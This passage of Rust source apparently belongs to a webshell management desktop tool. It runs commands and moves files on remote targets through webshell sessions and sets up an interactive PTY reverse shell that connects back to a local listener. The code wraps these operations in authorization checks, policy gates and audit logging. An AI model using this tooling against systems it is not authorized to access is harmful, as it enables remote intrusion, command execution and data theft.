) -> Result<serde_json::Value, String> {
    blocking(app, move |state| {
        let ctx = session_ctx(state, &session_id)?;
        let (session, _) = {
            let mut sessions = state
                .sessions
                .lock()
                .map_err(|_| "会话锁异常".to_string())?;
            let shell = sessions
                .get(&session_id)
                .ok_or_else(|| "会话不存在或已过期，请重新连接".to_string())?;
            (shell.state.clone(), ())
        };
        // 回调地址：目标从**它的**网络位置回连本机，因此必须是目标可达的地址
        // （默认 127.0.0.1 仅适用于本机目标/端口转发场景）。
        let callback = callback_host
            .as_deref()
            .map(str::trim)
            .filter(|value| !value.is_empty())
            .unwrap_or("127.0.0.1")
            .to_string();
        dosword_sdk::feature_plugins::validate_host_arg(&callback)
            .map_err(|error| format!("回调地址无效：{error}"))?;
        let loopback = matches!(callback.as_str(), "127.0.0.1" | "localhost" | "::1");
        let bind_addr = if loopback { "127.0.0.1:0" } else { "0.0.0.0:0" };
        policy::run(
            state,
            session_gate(
                "os.exec",
                policy::Caller::Human,
                &ctx,
                serde_json::json!({
                    "command": "super_terminal",
                    "mode": "pty",
                    "callback_host": callback,
                }),
            ),
            || {
                // 1) 本地监听随机端口
                let listener = std::net::TcpListener::bind(bind_addr)
                    .map_err(|error| format!("PTY 监听绑定失败（{bind_addr}）：{error}"))?;
                listener
                    .set_nonblocking(true)
                    .map_err(|error| format!("PTY 监听设置失败：{error}"))?;
                let port = listener
                    .local_addr()
                    .map_err(|error| format!("PTY 监听地址获取失败：{error}"))?
                    .port();
                // 2) 目标执行 PTY 反弹载荷（后台模式）
                let protocol = state
                    .protocols
                    .get(&ctx.shell.protocol_id)
                    .ok_or_else(|| format!("未知协议：{}", ctx.shell.protocol_id))?;
                // A2：运行时取自会话上下文（PHP 会话走 PHP 载荷，JSP 等协议按自身 run_code 通道）
                let runtime = if ctx.shell.runtime.is_empty() {
                    "php"
                } else {
                    &ctx.shell.runtime
                };
                let out =
                    <dosword_sdk::feature_plugins::SuperTerminalPlugin as FeaturePlugin>::execute(
                        &dosword_sdk::feature_plugins::SuperTerminalPlugin,
                        protocol,
                        session.as_ref(),
                        runtime,
                        &serde_json::json!({"host": callback, "port": port, "background": true}),
                        &ctx.settings,
                    )
                    .map_err(|error| format!("PTY 反弹载荷执行失败：{error}"))?;
                if out.get("ok").and_then(|v| v.as_bool()) != Some(true) {
                    return Err(format!(
                        "PTY 反弹未启动：{}",
                        out.get("error")
                            .and_then(|v| v.as_str())
                            .unwrap_or("未知错误")
                    ));
                }
                // 3) 等待目标回连（最长 12 秒）
                let deadline = std::time::Instant::now() + std::time::Duration::from_secs(12);
                loop {
                    match listener.accept() {
                        Ok((stream, peer)) => {
                            let pty_id = state.ptys.insert(&session_id, stream);
                            // S9：PTY 会话建立审计
                            let _ = state
                                .database
                                .lock()
                                .map_err(|_| "数据库锁异常".to_string())
                                .and_then(|database| {
                                    database
                                .record_audit(
                                    None,
                                    Some(&session_id),
                                    "pty.start",
                                    "success",
                                    &format!(
                                        "建立交互式 PTY 会话（回调 {callback}:{port}，来源 {peer}）"
                                    ),
                                )
                                .map_err(|error| error.to_string())
                                });
                            return Ok(serde_json::json!({
                                "ptyId": pty_id,
                                "port": port,
                                "callbackHost": callback,
                            }));
                        }
                        Err(error) if error.kind() == std::io::ErrorKind::WouldBlock => {
                            if std::time::Instant::now() > deadline {
                                return Err(format!(
                                    "PTY 会话建立超时（目标未回连 {callback}:{port}）：\
                             请确认回调地址是目标可达的本机地址（跨网段/NAT 场景需端口转发）"
                                ));
                            }
                            std::thread::sleep(std::time::Duration::from_millis(120));
                        }
                        Err(error) => return Err(format!("PTY 接受连接失败：{error}")),
                    }
                }
            },
        )
    })
    .await
}

/// 复检 PTY 归属会话是否仍然存活（过期/断开的会话不得继续操作其 PTY 流）。
///
/// 会话 TTL 到期或 `http_enabled` 被关闭时，PTY 必须一并失效，
/// 否则交互式 shell 会绕过授权门继续可用。
fn require_pty_owner_alive(state: &AppState, pty_id: &str) -> Result<String, String> {
    let owner = state
        .ptys
        .owner_of(pty_id)
        .ok_or_else(|| "PTY 会话不存在或已关闭".to_string())?;
    let mut sessions = state
        .sessions
        .lock()
        .map_err(|_| "会话锁异常".to_string())?;
    if sessions.get(&owner).is_none() {
        drop(sessions);
        state.ptys.close(pty_id);
        return Err("PTY 所属会话已过期或已断开，交互式终端已失效".to_string());
    }
    Ok(owner)
}

/// 向 PTY 会话写入数据（base64）。
#[tauri::command]
pub async fn pty_write(pty_id: String, data_b64: String, app: AppHandle) -> Result<(), String> {
    blocking(app, move |state| {
        let owner = require_pty_owner_alive(state, &pty_id)?;
        acquire_token(state, &owner, 1.0, std::time::Duration::from_secs(2))?;
        let bytes = base64::engine::general_purpose::STANDARD
            .decode(data_b64)
            .map_err(|error| format!("PTY 输入解码失败：{error}"))?;
        state.ptys.write(&pty_id, &bytes)
    })
    .await
}

/// 非阻塞读取 PTY 输出（base64）。
#[tauri::command]
pub async fn pty_read(pty_id: String, app: AppHandle) -> Result<serde_json::Value, String> {
    blocking(app, move |state| {
        let owner = match require_pty_owner_alive(state, &pty_id) {
            Ok(owner) => owner,
            Err(error) => {
                return Ok(serde_json::json!({
                    "data": "",
                    "closed": true,
                    "error": error,
                }));
            }
        };
        // 背压：轮询过快时本次返回空（前端按固定节奏再轮询即可）
        if acquire_token(state, &owner, 1.0, std::time::Duration::from_millis(100)).is_err() {
            return Ok(serde_json::json!({
                "data": "",
                "closed": false,
                "throttled": true,
            }));
        }
        match state.ptys.read(&pty_id) {
            Ok(bytes) => Ok(serde_json::json!({
                "data": base64::engine::general_purpose::STANDARD.encode(bytes),
                "closed": false,
            })),
            Err(error) => Ok(serde_json::json!({
                "data": "",
                "closed": true,
                "error": error,
            })),
        }
    })
    .await
}

/// 关闭 PTY 会话。
#[tauri::command]
pub async fn pty_close(pty_id: String, app: AppHandle) -> Result<(), String> {
    blocking(app, move |state| {
        state.ptys.close(&pty_id);
        Ok(())
    })
    .await
}

/// 读取活跃会话缓存的环境信息（供详情页从列表进入时补全连接信息）。
#[tauri::command]
pub async fn get_session_probe(session_id: String, app: AppHandle) -> Result<ProbeResult, String> {
    blocking(app, move |state| {
        // 与文件/命令操作一致：过期检查（快照优先，缺失时回退查库）
        let _ctx = session_ctx(state, &session_id)?;
        let mut sessions = state
            .sessions
            .lock()
            .map_err(|_| "会话锁异常".to_string())?;
        let session = sessions
            .get(&session_id)
            .ok_or_else(|| "会话不存在或已过期".to_string())?;
        Ok(session.info.clone())
    })
    .await
}

#[tauri::command]
pub async fn disconnect_shell(session_id: String, app: AppHandle) -> Result<(), String> {
    blocking(app, move |state| disconnect_shell_impl(state, &session_id)).await
}

/// 断开会话的内部实现（命令层与 Playbook 共用）。
pub fn disconnect_shell_impl(state: &AppState, session_id: &str) -> Result<(), String> {
    // 先把会话取出来并**释放会话锁**：`if let Some(x) = state.sessions.lock()?.remove(..)`
    // 的临时守卫会活到整个 if-let 结束，于是下面的 audit（写库 + fsync）全程持全局会话锁，
    // 挡住其他会话的一切操作（锁序约定见 AppState 文档）。
    let removed = {
        let mut sessions = state
            .sessions
            .lock()
            .map_err(|_| "会话锁异常".to_string())?;
        sessions.remove(session_id)
    };
    let Some(session) = removed else {
        return Ok(());
    };
    // F2：断开会话时级联清理其全部 PTY 流
    state.ptys.close_for_session(session_id);
    audit(
        state,
        &session.workspace_id,
        Some(&session.profile_id),
        "shell.disconnect",
        "success",
        "断开连接",
    );
    Ok(())
}

/// W6：执行一份 YAML Playbook（CI / 脚本化回归）。
///
/// 动作直接复用服务层（授权复查、审计、会话管理全部沿用既有门禁）；
/// 返回逐步骤报告，任何一步失败（含断言）`ok=false`，便于 CI 判定。
#[tauri::command]
pub async fn run_playbook(yaml: String, app: AppHandle) -> Result<PlaybookReport, String> {
    blocking(app, move |state| {
        let gate = policy::GateRequest::new(
            "playbook.run",
            policy::Caller::Human,
            serde_json::json!({
                "sha256": policy::sha256_hex(&yaml),
                "bytes": yaml.len(),
            }),
        )
        .target("playbook");
        policy::run(state, gate, || {
            let report = crate::playbook::run(state, &yaml)?;
            audit(
                state,
                "system",
                None,
                "playbook.run",
                if report.ok { "success" } else { "error" },
                &format!(
                    "Playbook「{}」：{} 步，{}",
                    report.name,
                    report.steps.len(),
                    if report.ok { "通过" } else { "失败" }
                ),
            );
            Ok(report)
        })
    })
    .await
}

#[tauri::command]
pub async fn list_sessions(app: AppHandle) -> Result<Vec<SessionInfo>, String> {
    blocking(app, move |state| {
        let mut sessions = state
            .sessions
            .lock()
            .map_err(|_| "会话锁异常".to_string())?;
        Ok(sessions.list())
    })
    .await
}

/// W4 心跳：对所有活跃会话做一次轻量探活，更新 `stale` 并返回最新会话列表。
///
/// 探活在会话锁外执行（先克隆 `Arc<dyn SessionState>`），单个目标的慢响应
/// 不会阻塞其它会话或 UI；心跳**不**刷新 `last_used_at`（TTL 语义不变）。
#[tauri::command]
pub async fn heartbeat_sessions(app: AppHandle) -> Result<Vec<SessionInfo>, String> {
    blocking(app, move |state| {
        let targets = {
            let mut sessions = state
                .sessions
                .lock()
                .map_err(|_| "会话锁异常".to_string())?;
            sessions.heartbeat_targets()
        };
        if targets.is_empty() {
            return Ok(Vec::new());
        }
        let settings = state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?
            .get_settings()
            .map_err(|error| error.to_string())?;
        // 锁外逐个探活（请求轻量、会话之间串行即可）
        let outcomes: Vec<(String, bool)> = targets
            .into_iter()
            .map(|(session_id, protocol_id, session)| {
                let alive = state
                    .protocols
                    .get(&protocol_id)
                    .map(|protocol| protocol.heartbeat(session.as_ref(), &settings).is_ok())
                    .unwrap_or(false);
                (session_id, alive)
            })
            .collect();
        let mut sessions = state
            .sessions
            .lock()
            .map_err(|_| "会话锁异常".to_string())?;
        for (session_id, alive) in outcomes {
            sessions.mark_heartbeat(&session_id, alive);
        }
        Ok(sessions.list())
    })
    .await
}

// --- 命令执行与文件操作 ---
//
// 统一模式：锁内取出会话 + Shell + 设置，并做授权轻量复查；锁外执行网络调用；
// 最后锁内写审计。

/// 会话命令上下文：会话、所属 Shell 与全局设置（已通过授权复查）。
pub struct SessionCtx<'a> {
    pub workspace_id: String,
    pub shell: ShellProfile,
    pub settings: AppSettings,
    pub protocol: &'a dyn Protocol,
}

/// 构造与会话上下文绑定的策略网关请求（target = Shell endpoint）。
pub fn session_gate(
    op: &str,
    caller: policy::Caller,
    ctx: &SessionCtx<'_>,
    params: serde_json::Value,
) -> policy::GateRequest {
    policy::GateRequest::new(op, caller, params).session(
        &ctx.shell.id,
        &ctx.workspace_id,
        &ctx.shell.endpoint,
    )
}

/// 从会话 ID 解析出会话命令上下文。
/// 锁内完成：会话取出 → Shell 查询 → 授权轻量复查（仅过期检查）→ 协议解析。
pub fn session_ctx<'a>(state: &'a AppState, session_id: &str) -> Result<SessionCtx<'a>, String> {
    let (profile_id, protocol_id, cached_profile, cached_settings, cached_workspace_expires) = {
        let mut sessions = state
            .sessions
            .lock()
            .map_err(|_| "会话锁异常".to_string())?;
        let session = sessions.get_mut(session_id)?;
        (
            session.profile_id.clone(),
            session.protocol_id.clone(),
            session.profile.clone(),
            session.settings.clone(),
            session.workspace_expires_at.clone(),
        )
    };

    let database = state
        .database
        .lock()
        .map_err(|_| "数据库锁异常".to_string())?;
    let shell = match cached_profile {
        Some(profile) => profile,
        None => database
            .shell(&profile_id)
            .map_err(|error| error.to_string())?
            .ok_or_else(|| "Shell 配置不存在".to_string())?,
    };
    // P5：授权复查优先用会话内快照（免查库）；快照失效/缺失时回退查库
    if cached_workspace_expires.is_some() {
        auth::workspace_alive_from_snapshot(cached_workspace_expires.as_deref())?;
    } else {
        auth::require_session_alive(&database, &shell)?;
    }
    let settings = match cached_settings {
        Some(settings) => settings,
        None => database.get_settings().map_err(|error| error.to_string())?,
    };
    let settings = state.effective_settings(settings);
    drop(database);

    let protocol = state
        .protocols
        .get(&protocol_id)
        .ok_or_else(|| format!("未知协议：{protocol_id}"))?;

    Ok(SessionCtx {
        workspace_id: shell.workspace_id.clone(),
        shell,
        settings,
        protocol,
    })
}

/// 短锁取出会话的协议状态（`Arc` 克隆），在锁外执行 `f`。
/// 网络调用不持有全局会话锁：单个慢请求不再阻塞其他会话。
/// W4 背压：从会话共享令牌桶取 `count` 个令牌（PTY 与文件分块共用）。
///
/// 超时仍未取到 → 明确报错（调用方应提示"稍后重试"而不是自动重试风暴）。
fn acquire_token(
    state: &AppState,
    session_id: &str,
    count: f64,
    timeout: std::time::Duration,
) -> Result<(), String> {
    let limiter = {
        let mut sessions = state
            .sessions
            .lock()
            .map_err(|_| "会话锁异常".to_string())?;
        sessions.limiter(session_id)?
    };
    let mut bucket = limiter.lock().map_err(|_| "限流器锁异常".to_string())?;
    if bucket.acquire(count, timeout) {
        Ok(())
    } else {
        Err("请求过于频繁（会话令牌桶已耗尽）：请稍后重试".to_string())
    }
}

pub fn with_session<T>(
    state: &AppState,
    session_id: &str,
    mut f: impl FnMut(&dyn SessionState) -> Result<T, ProtocolError>,
) -> Result<T, String> {
    let session = {
        let mut sessions = state
            .sessions
            .lock()
            .map_err(|_| "会话锁异常".to_string())?;
        let session = sessions.get_mut(session_id)?;
        session.state.clone()
    };
    match f(session.as_ref()) {
        Ok(value) => Ok(value),
        // E4：网络类错误自动重连一次（目标短暂不可达/重启后 stub 仍在）
        Err(error) if is_reconnectable(&error) => match reconnect_session(state, session_id) {
            Ok(()) => {
                let session = {
                    let mut sessions = state
                        .sessions
                        .lock()
                        .map_err(|_| "会话锁异常".to_string())?;
                    let session = sessions.get_mut(session_id)?;
                    session.state.clone()
                };
                match f(session.as_ref()) {
                    Ok(value) => Ok(value),
                    Err(error) => {
                        note_status_anomaly(state, session_id, &error);
                        Err(error.to_string())
                    }
                }
            }
            Err(_) => Err(error.to_string()),
        },
        Err(error) => {
            note_status_anomaly(state, session_id, &error);
            Err(error.to_string())
        }
    }
}

/// P2：异常状态码（403 / 429 / 502）把该目标的防御画像提前置为过期，
/// 下一次 L2/L3 操作会被策略网关收紧为 HITL，迫使刷新画像后再继续。
fn note_status_anomaly(state: &AppState, session_id: &str, error: &ProtocolError) {
    let ProtocolError::HttpStatus(code, _) = error else {
        return;
    };
    if !matches!(*code, 403 | 429 | 502) {
        return;
    }
    let profile_id = state.sessions.lock().ok().and_then(|mut sessions| {
        sessions
            .get_mut(session_id)
            .ok()
            .map(|session| session.profile_id.clone())
    });
    if let Some(profile_id) = profile_id {
        let _ = crate::profile::mark_anomaly(state, &profile_id, *code);
    }
}

/// S11：判断错误是否值得自动重连——仅网络层失败（业务错误如密码错误/404/服务端报错不重连）。
fn is_reconnectable(error: &ProtocolError) -> bool {
    matches!(error, ProtocolError::Network(_))
}

/// E4：重建协议会话（连接成功则替换 SessionManager 中的状态与信息）。
///
/// 重连同样要过授权门：目标可能已超出授权范围、Workspace 可能已到期、
/// 真实网络开关可能已被关闭——此前直接 `protocol.connect` 会绕过全部检查。
fn reconnect_session(state: &AppState, session_id: &str) -> Result<(), String> {
    let (profile_id, protocol_id, cached_profile) = {
        let mut sessions = state
            .sessions
            .lock()
            .map_err(|_| "会话锁异常".to_string())?;
        let session = sessions.get_mut(session_id)?;
        (
            session.profile_id.clone(),
            session.protocol_id.clone(),
            session.profile.clone(),
        )
    };
    let database = state
        .database
        .lock()
        .map_err(|_| "数据库锁异常".to_string())?;
    let profile = match cached_profile {
        Some(profile) => profile,
        None => database
            .shell(&profile_id)
            .map_err(|error| error.to_string())?
            .ok_or_else(|| "Shell 配置不存在".to_string())?,
    };
    let settings = database.get_settings().map_err(|error| error.to_string())?;
    drop(database);
    let protocol = state
        .protocols
        .get(&protocol_id)
        .ok_or_else(|| format!("未知协议：{protocol_id}"))?;
    require_authorized_for(state, &profile, &settings)?;
    let (new_state, probe) = protocol
        .connect(&profile, &settings)
        .map_err(|error| format!("自动重连失败：{error}"))?;
    let mut sessions = state
        .sessions
        .lock()
        .map_err(|_| "会话锁异常".to_string())?;
    if let Ok(session) = sessions.get_mut(session_id) {
        session.state = Arc::from(new_state);
        session.info = probe;
    }
    Ok(())
}

#[tauri::command]
pub async fn execute_command(
    session_id: String,
    command: String,
    app: AppHandle,
) -> Result<CommandOutput, String> {
    execute_command_with_caller(policy::Caller::Human, session_id, command, app).await
}

/// 带调用方身份的实现（MCP 传 [`policy::Caller::Mcp`]）。
pub async fn execute_command_with_caller(
    caller: policy::Caller,
    session_id: String,
    command: String,
    app: AppHandle,
) -> Result<CommandOutput, String> {
    blocking(app, move |state| {
        let ctx = session_ctx(state, &session_id)?;
        policy::run(
            state,
            session_gate(
                "os.exec",
                caller,
                &ctx,
                serde_json::json!({ "command": command, "mode": "command" }),
            ),
            || {
                let output = with_session(state, &session_id, |session| {
                    ctx.protocol
                        .execute_command(session, &command, &ctx.settings)
                })
                .inspect_err(|error| {
                    audit(
                        state,
                        &ctx.workspace_id,
                        Some(&ctx.shell.id),
                        "shell.exec",
                        "error",
                        error,
                    )
                })?;
                audit(
                    state,
                    &ctx.workspace_id,
                    Some(&ctx.shell.id),
                    "shell.exec",
                    "success",
                    &format!("执行命令：{command}"),
                );
                Ok(output)
            },
        )
    })
    .await
}

#[tauri::command]
pub async fn list_dir(
    session_id: String,
    path: String,
    app: AppHandle,
) -> Result<DirListing, String> {
    blocking(app, move |state| {
        let ctx = session_ctx(state, &session_id)?;
        // 目录缓存（TTL 5s）：命中直接返回，避免大目录重复网络往返
        let cache_key = (session_id.clone(), path.clone());
        if let Ok(mut cache) = state.dir_cache.lock()
            && let Some(listing) = cache.get(&cache_key, std::time::Duration::from_secs(5))
        {
            return Ok((*listing).clone());
        }
        let listing = with_session(state, &session_id, |session| {
            ctx.protocol.list_dir(session, &path, &ctx.settings)
        })
        .inspect_err(|error| {
            audit(
                state,
                &ctx.workspace_id,
                Some(&ctx.shell.id),
                "file.list",
                "error",
                error,
            )
        })?;
        let listing_arc = std::sync::Arc::new(listing);
        if let Ok(mut cache) = state.dir_cache.lock() {
            cache.insert(
                cache_key,
                (
                    std::time::Instant::now(),
                    std::sync::Arc::clone(&listing_arc),
                ),
            );
        }
        audit(
            state,
            &ctx.workspace_id,
            Some(&ctx.shell.id),
            "file.list",
            "success",
            &format!("浏览目录：{path}"),
        );
        Ok((*listing_arc).clone())
    })
    .await
}

/// 写操作后失效该会话的全部目录缓存（保证一致性）。
fn invalidate_dir_cache(state: &AppState, session_id: &str) {
    if let Ok(mut cache) = state.dir_cache.lock() {
        cache.invalidate_session(session_id);
    }
}

/// E2：批量目录浏览（一次往返返回多个目录，减少 RPC 次数）。
#[tauri::command]
pub async fn batch_list_dir(
    session_id: String,
    paths: Vec<String>,
    app: AppHandle,
) -> Result<serde_json::Value, String> {
    blocking(app, move |state| {
        let ctx = session_ctx(state, &session_id)?;
        let mut results = serde_json::Map::new();

        // 1) 目录缓存命中直接返回（5s TTL）
        let mut missing: Vec<String> = Vec::new();
        for path in &paths {
            let cache_key = (session_id.clone(), path.clone());
            let hit = state
                .dir_cache
                .lock()
                .ok()
                .and_then(|mut cache| cache.get(&cache_key, std::time::Duration::from_secs(5)));
            match hit.and_then(|listing| serde_json::to_value(&*listing).ok()) {
                Some(value) => {
                    results.insert(path.clone(), value);
                }
                None => missing.push(path.clone()),
            }
        }

        // 2) 多路复用（W4）：一次往返取回全部未命中路径。
        //    只有 NATIVE / 分阶段通道支持（服务端有统一分发器）；
        //    不支持时回退到逐个并行拉取。
        if !missing.is_empty() {
            let session = {
                let mut sessions = state
                    .sessions
                    .lock()
                    .map_err(|_| "会话锁异常".to_string())?;
                sessions.get_mut(&session_id)?.state.clone()
            };
            match ctx
                .protocol
                .batch_list_dir(session.as_ref(), &missing, &ctx.settings)
            {
                Ok(items) => {
                    for (path, listing) in items {
                        match listing {
                            Ok(listing) => {
                                let listing = std::sync::Arc::new(listing);
                                if let Ok(mut cache) = state.dir_cache.lock() {
                                    cache.insert(
                                        (session_id.clone(), path.clone()),
                                        (
                                            std::time::Instant::now(),
                                            std::sync::Arc::clone(&listing),
                                        ),
                                    );
                                }
                                match serde_json::to_value(&*listing) {
                                    Ok(value) => {
                                        results.insert(path, value);
                                    }
                                    Err(error) => {
                                        results.insert(
                                            path,
                                            serde_json::json!({ "ok": false, "error": error.to_string() }),
                                        );
                                    }
                                }
                            }
                            // 逐目录容错：不存在的目录很常见，不应让整批失败
                            Err(error) => {
                                results.insert(
                                    path,
                                    serde_json::json!({ "ok": false, "error": format!("浏览失败：{error}") }),
                                );
                            }
                        }
                    }
                }
                Err(ProtocolError::NotSupported(_)) => {
                    for (path, value) in fetch_dirs_parallel(state, &session_id, &missing, &ctx) {
                        match value {
                            Ok(listing) => {
                                results.insert(path, listing);
                            }
                            Err(error) => {
                                results.insert(
                                    path,
                                    serde_json::json!({ "ok": false, "error": error }),
                                );
                            }
                        }
                    }
                }
                Err(error) => return Err(error.to_string()),
            }
        }

        Ok(serde_json::Value::Object(results))
    })
    .await
}

/// 逐个并行拉取目录（上限 4 线程）。供不支持多路复用的协议回退。
fn fetch_dirs_parallel(
    state: &AppState,
    session_id: &str,
    paths: &[String],
    ctx: &SessionCtx<'_>,
) -> Vec<(String, Result<serde_json::Value, String>)> {
    let workers = paths.len().clamp(1, 4);
    std::thread::scope(|scope| {
        let mut handles = Vec::with_capacity(workers);
        for worker in 0..workers {
            handles.push(scope.spawn(move || {
                let mut out = Vec::new();
                let mut index = worker;
                while index < paths.len() {
                    let path = &paths[index];
                    let cache_key = (session_id.to_string(), path.clone());
                    let cache_hit = state.dir_cache.lock().ok().and_then(|mut cache| {
                        cache.get(&cache_key, std::time::Duration::from_secs(5))
                    });
                    let listing = match cache_hit {
                        Some(listing) => (*listing).clone(),
                        None => {
                            match with_session(state, session_id, |session| {
                                ctx.protocol.list_dir(session, path, &ctx.settings)
                            }) {
                                Ok(listing) => {
                                    let listing = std::sync::Arc::new(listing);
                                    if let Ok(mut cache) = state.dir_cache.lock() {
                                        cache.insert(
                                            cache_key,
                                            (
                                                std::time::Instant::now(),
                                                std::sync::Arc::clone(&listing),
                                            ),
                                        );
                                    }
                                    (*listing).clone()
                                }
                                Err(error) => {
                                    out.push((
                                        path.clone(),
                                        Err(format!("浏览 {path} 失败：{error}")),
                                    ));
                                    index += workers;
                                    continue;
                                }
                            }
                        }
                    };
                    out.push((
                        path.clone(),
                        serde_json::to_value(listing).map_err(|error| error.to_string()),
                    ));
                    index += workers;
                }
                out
            }));
        }
        handles
            .into_iter()
            .flat_map(|handle| handle.join().unwrap_or_default())
            .collect()
    })
}

#[tauri::command]
pub async fn read_file(
    session_id: String,
    path: String,
    app: AppHandle,
) -> Result<FileContent, String> {
    blocking(app, move |state| {
        let ctx = session_ctx(state, &session_id)?;
        let bytes = with_session(state, &session_id, |session| {
            ctx.protocol.read_file(session, &path, &ctx.settings)
        })
        .inspect_err(|error| {
            audit(
                state,
                &ctx.workspace_id,
                Some(&ctx.shell.id),
                "file.read",
                "error",
                error,
            )
        })?;
        let content_b64 = base64::engine::general_purpose::STANDARD.encode(&bytes);
        let name = path.rsplit(['/', '\\']).next().unwrap_or(&path).to_string();
        audit(
            state,
            &ctx.workspace_id,
            Some(&ctx.shell.id),
            "file.read",
            "success",
            &format!("读取文件：{path}"),
        );
        Ok(FileContent {
            name,
            size: bytes.len() as u64,
            content_b64,
        })
    })
    .await
}

#[tauri::command]
pub async fn write_file(
    session_id: String,
    path: String,
    content_b64: String,
    app: AppHandle,
) -> Result<(), String> {
    blocking(app, move |state| {
        let bytes = base64::engine::general_purpose::STANDARD
            .decode(&content_b64)
            .map_err(|_| "文件内容不是合法 Base64".to_string())?;
        let ctx = session_ctx(state, &session_id)?;
        policy::run(
            state,
            session_gate(
                "fs.write",
                policy::Caller::Human,
                &ctx,
                serde_json::json!({
                    "path": path,
                    "size": bytes.len(),
                    "content_sha256": policy::sha256_hex_bytes(&bytes),
                }),
            ),
            || {
                with_session(state, &session_id, |session| {
                    ctx.protocol
                        .write_file(session, &path, &bytes, &ctx.settings)
                })
                .inspect_err(|error| {
                    audit(
                        state,
                        &ctx.workspace_id,
                        Some(&ctx.shell.id),
                        "file.write",
                        "error",
                        error,
                    )
                })?;
                invalidate_dir_cache(state, &session_id);
                audit(
                    state,
                    &ctx.workspace_id,
                    Some(&ctx.shell.id),
                    "file.write",
                    "success",
                    &format!("写入文件：{path}（{} 字节）", bytes.len()),
                );
                Ok(())
            },
        )
    })
    .await
}

#[tauri::command]
pub async fn upload_file(
    session_id: String,
    remote_path: String,
    content_b64: String,
    app: AppHandle,
) -> Result<(), String> {
    blocking(app, move |state| {
        // 上传复用写入通道，审计动作修正为 file.upload
        let ctx = session_ctx(state, &session_id)?;
        policy::run(
            state,
            session_gate(
                "fs.write",
                policy::Caller::Human,
                &ctx,
                serde_json::json!({
                    "path": remote_path,
                    "encoded_size": content_b64.len(),
                    "encoded_sha256": policy::sha256_hex(&content_b64),
                }),
            ),
            || {
                // P7：流式 base64 解码分块（每块解码 chunk_size_mb 对应长度后立即发送，
                // 内存峰值从「整文件×2」降到单块；base64 按 4 字符对齐切片）
                let chunk_bytes = ctx.settings.chunk_size_mb.max(1) * 1024 * 1024;
                let b64_per_chunk = (chunk_bytes / 3 * 4) as usize;
                let total = content_b64.len();
                let mut b64_offset = 0usize;
                let mut byte_offset = 0u64;
                while b64_offset < total {
                    let mut end = (b64_offset + b64_per_chunk).min(total);
                    end -= (end - b64_offset) % 4;
                    if end <= b64_offset {
                        break;
                    }
                    let decoded = base64::engine::general_purpose::STANDARD
                        .decode(base64_slice(&content_b64, b64_offset, end)?)
                        .map_err(|_| "文件内容不是合法 Base64".to_string())?;
                    acquire_token(state, &session_id, 1.0, std::time::Duration::from_secs(2))?;
                    with_session(state, &session_id, |session| {
                        ctx.protocol.write_chunk(
                            session,
                            &remote_path,
                            &decoded,
                            byte_offset,
                            &ctx.settings,
                        )
                    })
                    .inspect_err(|error| {
                        audit(
                            state,
                            &ctx.workspace_id,
                            Some(&ctx.shell.id),
                            "file.upload",
                            "error",
                            error,
                        )
                    })?;
                    byte_offset += decoded.len() as u64;
                    b64_offset = end;
                }
                // 尾部不足 4 字符的残余
                if b64_offset < total {
                    let decoded = base64::engine::general_purpose::STANDARD
                        .decode(base64_slice(&content_b64, b64_offset, total)?)
                        .map_err(|_| "文件内容不是合法 Base64".to_string())?;
                    with_session(state, &session_id, |session| {
                        ctx.protocol.write_chunk(
                            session,
                            &remote_path,
                            &decoded,
                            byte_offset,
                            &ctx.settings,
                        )
                    })
                    .inspect_err(|error| {
                        audit(
                            state,
                            &ctx.workspace_id,
                            Some(&ctx.shell.id),
                            "file.upload",
                            "error",
                            error,
                        )
                    })?;
                }
                invalidate_dir_cache(state, &session_id);
                audit(
                    state,
                    &ctx.workspace_id,
                    Some(&ctx.shell.id),
                    "file.upload",
                    "success",
                    &format!("上传文件：{remote_path}（{} 字节）", byte_offset),
                );
                Ok(())
            },
        )
    })
    .await
}

#[tauri::command]
pub async fn write_chunk(
    session_id: String,
    path: String,
    content_b64: String,
    offset: u64,
    app: AppHandle,
) -> Result<(), String> {
    write_chunk_with_caller(
        policy::Caller::Human,
        session_id,
        path,
        content_b64,
        offset,
        app,
    )
    .await
}

pub async fn write_chunk_with_caller(
    caller: policy::Caller,
    session_id: String,
    path: String,
    content_b64: String,
    offset: u64,
    app: AppHandle,
) -> Result<(), String> {
    blocking(app, move |state| {
        let bytes = base64::engine::general_purpose::STANDARD
            .decode(&content_b64)
            .map_err(|_| "文件内容不是合法 Base64".to_string())?;
        let ctx = session_ctx(state, &session_id)?;
        policy::run(
            state,
            session_gate(
                "fs.write",
                caller,
                &ctx,
                serde_json::json!({
                    "path": path,
                    "offset": offset,
                    "size": bytes.len(),
                    "content_sha256": policy::sha256_hex_bytes(&bytes),
                }),
            ),
            || {
                acquire_token(state, &session_id, 1.0, std::time::Duration::from_secs(2))?;
                with_session(state, &session_id, |session| {
                    ctx.protocol
                        .write_chunk(session, &path, &bytes, offset, &ctx.settings)
                })
                .inspect_err(|error| {
                    audit(
                        state,
                        &ctx.workspace_id,
                        Some(&ctx.shell.id),
                        "file.write",
                        "error",
                        error,
                    )
                })?;
                invalidate_dir_cache(state, &session_id);
                // W4：若本次上传由 `upload_begin` 建立了检查点，记录已写入偏移
                if let Ok(mut checkpoints) = state.upload_checkpoints.lock()
                    && let Some(checkpoint) =
                        checkpoints.get_mut(&(session_id.clone(), path.clone()))
                {
                    checkpoint.written = checkpoint.written.max(offset + bytes.len() as u64);
                }
                audit(
                    state,
                    &ctx.workspace_id,
                    Some(&ctx.shell.id),
                    "file.write",
                    "success",
                    &format!("写入文件：{path}（偏移 {offset}，{} 字节）", bytes.len()),
                );
                Ok(())
            },
        )
    })
    .await
}

/// W4 断点续传：开始一次上传，返回可续传的字节偏移（`None` = 从头开始）。
///
/// 只有「同一会话 + 同一远端路径 + 相同源文件大小/修改时间 + 远端文件长度
/// 与检查点一致」时才续传；其余情况一律从头开始 —— 避免把同名但内容不同的
/// 文件拼坏，也避免远端文件被外部改动后续传出错误内容。
#[tauri::command]
pub async fn upload_begin(
    session_id: String,
    remote_path: String,
    size: u64,
    last_modified: i64,
    app: AppHandle,
) -> Result<Option<u64>, String> {
    blocking(app, move |state| {
        let ctx = session_ctx(state, &session_id)?;
        let remote_size = remote_file_size(state, &ctx, &session_id, &remote_path);
        let key = (session_id.clone(), remote_path.clone());
        let mut checkpoints = state
            .upload_checkpoints
            .lock()
            .map_err(|_| "检查点锁异常".to_string())?;
        match checkpoints.get_mut(&key) {
            Some(checkpoint)
                if checkpoint.size == size
                    && checkpoint.last_modified == last_modified
                    && checkpoint.written > 0 =>
            {
                if remote_size == Some(checkpoint.written) {
